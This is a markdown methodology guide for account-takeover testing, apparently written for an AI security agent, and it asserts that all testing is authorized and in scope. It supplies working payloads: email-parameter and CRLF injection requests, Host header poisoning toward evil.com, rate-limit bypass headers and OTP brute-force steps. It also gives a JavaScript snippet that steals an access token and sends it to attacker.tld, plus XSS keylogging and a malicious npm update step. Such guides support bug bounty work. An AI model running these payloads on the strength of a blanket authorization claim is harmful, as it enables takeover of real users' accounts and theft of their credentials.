# Account Takeover — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Password Reset Token Leaks** — Referrer header, response body, predictable tokens
2. **Email Change Without Verification** — Change email → reset password → takeover
3. **Phone Number Takeover** — Change phone → SMS OTP → takeover
4. **OAuth Linking** — Link attacker's OAuth to victim's account
5. **CSRF on Critical Actions** — Change email/password via CSRF
6. **Session Hijacking** — XSS → steal session, session fixation
7. **Host Header Injection** — Poison reset link domain via Host/X-Forwarded-Host
8. **Unicode Normalization** — Register confusable email to steal reset/login flows
9. **CORS Misconfiguration** — Steal tokens/sessions cross-origin
10. **Pre-Account Takeover** — Register with victim email before they sign up via OAuth
11. **QR/Cross-Device Login Abuse** — Replay or brute-force device-code/QR flows
12. **Magic Link Redirect Hijack** — Redirect passwordless login links to attacker origin
13. **Response Manipulation** — Flip auth booleans client-side when server doesn't enforce
14. **Predictable SSO/Bearer Cookies** — Brute-force timestamp-based session tokens
15. **Trusted Device Cookie Leakage** — Steal device trust tokens via batch API chaining

## Testing Methodology

### Step 1: Map Account-Critical Endpoints
- Change email, change password, change phone
- Link/unlink OAuth providers
- API key management, account deletion
- Password reset, magic link login, security question flows
- QR/device-code login, cross-device approval endpoints
- Invite/team-join endpoints (may accept password fields)

### Step 2: Test for Missing Verification
- Change email: Does it require current password? Email confirmation?
- Change password: Does it require current password?
- OAuth link: Does it verify ownership?
- Security question update: Does it check the authenticated user's identity or trust a `username` parameter?

### Step 3: Test for Race Conditions
- Simultaneous email change requests
- Simultaneous password reset + login
- Race between verification and action

### Step 4: Chain for Full ATO
- IDOR → read victim token → ATO
- XSS → steal session → ATO
- CSRF → change email → reset password → ATO
- OAuth misconfiguration → link to victim account → ATO
- Host header injection → reset link to attacker domain → ATO
- Unicode normalization → confusable email → receive victim's reset → ATO
- CORS → steal access token → ATO
- QR code replay → authenticate attacker browser as victim → ATO

---

## Password Reset Attacks

### Dual-Parameter Email Injection
Send the victim's email plus your email as a second parameter. The server may send the reset link to both.

```
POST /reset
email=victim@tld.xyz&email=hacker@tld.xyz

POST /reset
email=victim@tld.xyz,hacker@tld.xyz

POST /reset
email=victim@tld.xyz;email=hacker@tld.xyz

POST /reset
email=victim@tld.xyz%0aemail=hacker@tld.xyz
```

Also try JSON array form:
```json
{"email": ["victim@mail.tld", "attacker@mail.tld"]}
```

### CRLF Injection in Reset Flows
Inject CRLF sequences to add headers or CC the attacker:

```
/resetPassword%0a%0dHost:attacker.com
email=victim@mail.tld%0a%0dcc:attacker@mail.tld
```

Also try with `X-Forwarded-Host`, `True-Client-IP`, `X-Host` headers via CRLF.

### Reset Token Brute Force
If the token is numeric or short, brute-force it. Use Burp IP Rotator or X-Forwarded-For rotation to bypass IP-based rate limits:

```
POST /reset
email=victim@tld.xyz&code=$BRUTE$
```

Rate limit bypass headers:
```
X-Forwarded-For: 1.1.1.1
X-Forwarded-For: 2.2.2.2
```

### Cross-Use of Your Own Reset Token
Request a reset for YOUR account, then try applying YOUR token against the VICTIM's email:

```
POST /reset
email=victim@tld.xyz&code=$YOUR_TOKEN$
```

### Token Predictability Analysis
Check if tokens are generated from:
- Timestamps (epoch milliseconds)
- Sequential user IDs
- Base64-encoded user data with no HMAC
- MD5/SHA1 of email + timestamp

If predictable, generate candidate tokens for the victim's reset window.

### Token Leakage in Response
Check the password reset response body — if the reset token is returned in the HTTP response itself, it's a direct ATO.

### Reusing Reset Tokens
Check if old reset links still work after:
- A new reset was requested
- The password was already changed
- The email was changed
- Redeemed from a different browser/device

Hunt for leaked reset links via `gau`, `wayback`, or `scan.io`.

### Host Header Poisoning
Inject attacker domain into the reset link via header manipulation:

```
Host: evil.com
X-Forwarded-Host: evil.com
X-Host: evil.com
X-Forwarded-For: evil.com
X-Forwarded-Proto: evil.com
X-Forwarded-Server: evil.com
X-HTTP-Host-Override: evil.com
Forwarded: host=evil.com
Referrer: https://evil.com
Origin: https://evil.com
```

Also try:
```
Host: site.com
Host: evil.com

Host: site.com:@evil.burpcollaborator.net
```

---

## OAuth / SSO Attacks

### OAuth to Account Takeover
- Link attacker's OAuth to victim's account via CSRF on the OAuth callback
- Steal OAuth `code` via open redirect in `redirect_uri`
- Replace `email` claim in OAuth response if server trusts unverified IdP emails
- Test `state` parameter: missing, predictable, or not bound to session

### Pre-Account Takeover
1. Register with victim's email on the platform, set a password
2. Wait for the victim to sign up via OAuth and confirm the account
3. The earlier password may still work — classic pre-ATO

### Predictable SSO / Bearer Cookies
Inspect post-login cookies for:
- 13-digit epoch timestamps
- Sequential values or trivially encoded IDs
- Unsigned JWT-like blobs

If predictable, brute-force candidate values within the victim's login window. Test cross-app SSO: use a mismatched app tag to force the cross-product resolution branch.

```
GET /protected.do HTTP/1.1
Host: target.tld
Cookie: CUSTOM_SSO_TICKET=<candidate>; CUSTOM_SSO_APP_TAG=<other-product>
```

---

## Unicode Normalization

### Email Confusable Registration
1. Identify victim account: `victim@gmail.com`
2. Register with a Unicode confusable: `vićtim@gmail.com` (uses Unicode `ć` U+0107)
3. If the platform normalizes Unicode on lookup but not on registration, password resets or logins for the original may route to your account

Unicode characters to try: https://en.wikipedia.org/wiki/List_of_Unicode_characters

### IdP Unicode Attack
- Create account on a third-party identity provider with confusable email (`vićtim@company.com`)
- If the IdP doesn't verify email, login via that IdP on the victim platform
- The platform may normalize the Unicode and match the victim account
- Also attack the domain part: `victim@ćompany.com` — register that domain

### Parser Disagreement
Different components (DB collation, SMTP server, OAuth/OIDC provider) may interpret the same mailbox differently:
- DB uses permissive collation → matches attacker row to victim
- Reset token is bound to the raw Unicode address, not canonical form
- Attacker receives the artifact or is logged in as victim

Test on: forgot-password, email-change, invite flows, and social login callbacks.

### Dot Trick (Gmail-specific)
Gmail ignores dots: `farhan@gmail.com` = `far.han@gmail.com`
If the app treats these as different accounts, register with the dotted variant and test for account collision.

---

## CSRF to Account Takeover

1. Open Account A, change email to one you own, intercept the request
2. Generate CSRF PoC from the intercepted request
3. If auth is fully cookie-based with no CSRF token, send the PoC to victim
4. If the form requires a UUID/UserID, check if it's exposed via:
   - Password reset pages
   - Profile endpoints
   - API responses
   - Referrer headers

---

## CORS Misconfiguration to ATO

1. Find an API endpoint that returns access tokens, session data, or secrets
2. Check CORS headers: does it allow arbitrary origins? Null origin? Subdomain wildcards?
3. If misconfigured, craft a page that fetches the sensitive data cross-origin:

```javascript
fetch('https://target.tld/api/me', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://attacker.tld/steal?token=' + d.access_token))
```

---

## XSS to Account Takeover

- Steal cookies: `document.cookie` exfiltration
- Steal localStorage tokens: `localStorage.getItem('token')`
- Attribute-only reflected XSS on login pages: hook `document.onkeypress` to exfiltrate keystrokes via `new Image().src` without submitting the form
- Cookie fixation via subdomain XSS or subdomain takeover

---

## Magic Links / Passwordless Login

### Redirect Hijacking
If the magic-link endpoint accepts `redirect_url`, `next`, `return_to`, or `callback`:
```json
POST /api/auth/magic-link
{"email": "victim@target.tld", "redirect_url": "https://attacker.tld/callback"}
```
The post-login redirect lands on the attacker origin, leaking the token.

### Mobile Deep Link Hijacking
On mobile, test custom URL schemes, Branch/app.link deep links, and unverified App/Universal Links. A malicious app can register the same handler and intercept the login token.

### Single-Use Verification
Verify the magic link is single-use and browser-bound:
- Open from two browsers
- Open from two profiles
- Open from webmail vs native mail client
- Open from browser vs native app

### Mail Scanner Pre-Fetch
Mail security products (Microsoft Defender Safe Links, etc.) may fetch magic link URLs before the user sees them. If the GET itself performs the action:
- The scanner consumes the single-use token (link expired for real user)
- Or the action is confirmed without user interaction (auto-approval)

Test: fetch the link with curl (no cookies) and check if the action fires.

---

## QR / Cross-Device Login

### Common Weaknesses
- **Unbound session**: approving the QR authenticates a different browser than the one that created it
- **Reusable codes**: same QR/device code authenticates multiple browsers
- **Predictable identifiers**: short, sequential, or client-generated `qrId`/`device_code`
- **Weak approval context**: mobile app doesn't show device/origin details

### Testing Workflow
1. Start flow in attacker browser, capture the polling endpoint
2. Reuse the same `qrId`/`device_code` from a second browser
3. Swap session identifiers between two accounts
4. Try parallel polling/races
5. Brute-force short QR identifiers
6. Test wallet/passkey cross-device: verify stale/redeemed/replayed codes are rejected

---

## Session & Cookie Attacks

### Old Cookie Reuse
1. Log in, save cookies
2. Log out, log in again (new cookies generated)
3. Try the OLD cookies — if they still work, session invalidation is broken

### Session Timeout Bypass
1. Save session cookie after login
2. Wait past the documented idle timeout (or 30min / few hours if undocumented)
3. Replay the saved request from a clean client (not the browser)
4. For absolute timeout: keep the session alive with scripted requests, check if it ever dies (8h, 12h, 24h)
5. If page shows "session expired": replay the request anyway (client-side timer only?)
6. After logout: replay old cookie — does the server-side session survive?

### Trusted Device Cookie Leakage via Batch API
If a batch/chained API lets you reference earlier subresponse fields:
1. Find a trusted-device cookie (SameSite=None, long-lived) used to relax recovery checks
2. Find an endpoint that returns the device ID in JSON (e.g., OAuth code exchange returning `machine_id`)
3. Use a batch API to chain: leak the device ID into an attacker-visible sink

```
POST https://target.tld/batch
batch=[
  {"method":"post","relative_url":"/oauth/access_token?client_id=APP","body":"code=CODE","name":"leaker"},
  {"method":"post","relative_url":"PAGE_ID/posts","body":"message={result=leaker:$.machine_id}"}
]
```

Replay the stolen device cookie — recovery now treats attacker's browser as trusted.

---

## Security Question Overwrite

If the "update security questions" flow takes a `username` parameter while the caller is authenticated:

```
POST /reset.php HTTP/1.1
Cookie: PHPSESSID=<low-priv>

username=admin&new_answer1=A&new_answer2=B&new_answer3=C
```

Then authenticate via the security-question login with YOUR answers to access the victim's account.

---

## Response Manipulation

If the client reduces auth decisions to a simple boolean:
1. Intercept the auth response
2. Change status code to `200 OK`
3. Change response body to `{"success": true}` or `{}`
4. Check if the client grants access regardless of what the server decided

---

## Logical Account Takeover

### Email Change Without Re-auth
1. Create two accounts (attacker + victim)
2. From attacker account, change email to a third email
3. If the flow allows changing to ANY email without re-authentication, send the change-email confirmation link to the victim — if their email gets changed, it's ATO

### Registration IDOR
While registering, try adding a `userID` parameter with another account's ID. Check if the target account's email/password gets overwritten.

### OTP Email Swap
If the app sends email + OTP together in the request body during login, change the email field — the server may not verify the OTP was issued to that email.

### Invite Flow Password Injection
When inviting users to a team, add `"password": "example123"` or `"pass": "example123"` to the invite request body — you may end up setting the invited user's password.

### Email Verification Bypass
1. Register as `attacker@test.com`, verify during signup
2. Change verified email to `victim@test.com` (no secondary verification required)
3. Now `victim@test.com` is associated with your account

### Change Email of Current Session (Social Engineering)
1. Request email change to attacker-controlled address
2. Receive the confirmation link
3. Send the confirmation link to victim (social engineering)
4. Victim's authenticated session confirms the attacker's email
5. Attacker resets password and takes over

---

## IDOR in Password Reset

1. After requesting a password reset, check for user IDs in the request URL and body
2. Replace IDs with victim's ID
3. If the reset token or OTP is bound to the user ID parameter (not server-side), you can reset any account

---

## Writeup-Sourced Advanced Techniques

### Web Timing Attacks for ATO (from PortSwigger Research)
Time-based side channels in password reset / login:
```
# Measure response time differences:
# - Valid email + wrong password: 150ms (bcrypt runs)
# - Invalid email: 50ms (early return)
# → Enumerate valid accounts via timing

# Reset token validation timing:
# - Valid token: slow (DB lookup + comparison)
# - Invalid token: fast (format check fails)
# → Brute force tokens using timing oracle

# Sandwich attack methodology:
# Send requests to target interleaved with baseline
# Statistical analysis reveals timing differences
```

### Password Reset Token Prediction (from "Ransacking your password reset tokens" - Positive Security)
```
# Weak token generation:
# - Based on timestamp → predict within window
# - Based on user ID → deterministic
# - Insufficient entropy → brute forceable
# - Sequential tokens → predict next from previous

# Race condition: request two resets simultaneously
# If token derived from timestamp, both may be identical
# Or: second token invalidates first → DoS on reset
```

### SSO Gadgets → ATO (from "(Web-)Insecurity Blog")
```
# SSO Gadget II: Unauthenticated CSTI to ATO
# 1. Find CSTI in SSO-integrated app
# 2. Template injection in callback URL or state parameter
# 3. Steal SSO token via template payload
# 4. Use token to authenticate as victim

# OAuth/SAML response manipulation:
# Modify email/username in SSO assertion
# If SP trusts IdP blindly → ATO of any account
```

### Custom OTP Brute Force Without Interaction (from bhavukjain1 writeup)
```
# If OTP generation has no rate limit:
# 1. Trigger OTP generation for victim
# 2. Brute force 4-6 digit OTP
# 3. No user interaction required
# Key: bypass rate limiting on OTP verification endpoint
# Techniques: IP rotation, null bytes, endpoint variations
```

### Entra ID / Azure AD Takeover (from Semperis "Syncjacking" writeup)
```
# Hard matching synchronization abuse in Entra Connect
# 1. Compromise on-prem AD account
# 2. Modify proxyAddresses to match cloud user
# 3. Entra Connect syncs and links accounts
# 4. On-prem creds now valid for cloud account
# Impact: on-prem AD compromise → Entra ID takeover
```

### React Debug Keystore Trust (from Meta/Facebook writeup)
```
# React Native apps ship with debug.keystore
# If platform trusts debug signing key:
# 1. Build malicious app signed with debug.keystore
# 2. App can access victim's OAuth tokens
# 3. Instagram ATO via debug-signed app
# Key: check if platform trusts default/known signing keys
```

### NPM Account Takeover (from npm writeup)
```
# Package registry account takeover:
# 1. Find user with unpublished/abandoned packages
# 2. Exploit registry-specific auth flows
# 3. Take over maintainer account
# 4. Push malicious package update → supply chain
```
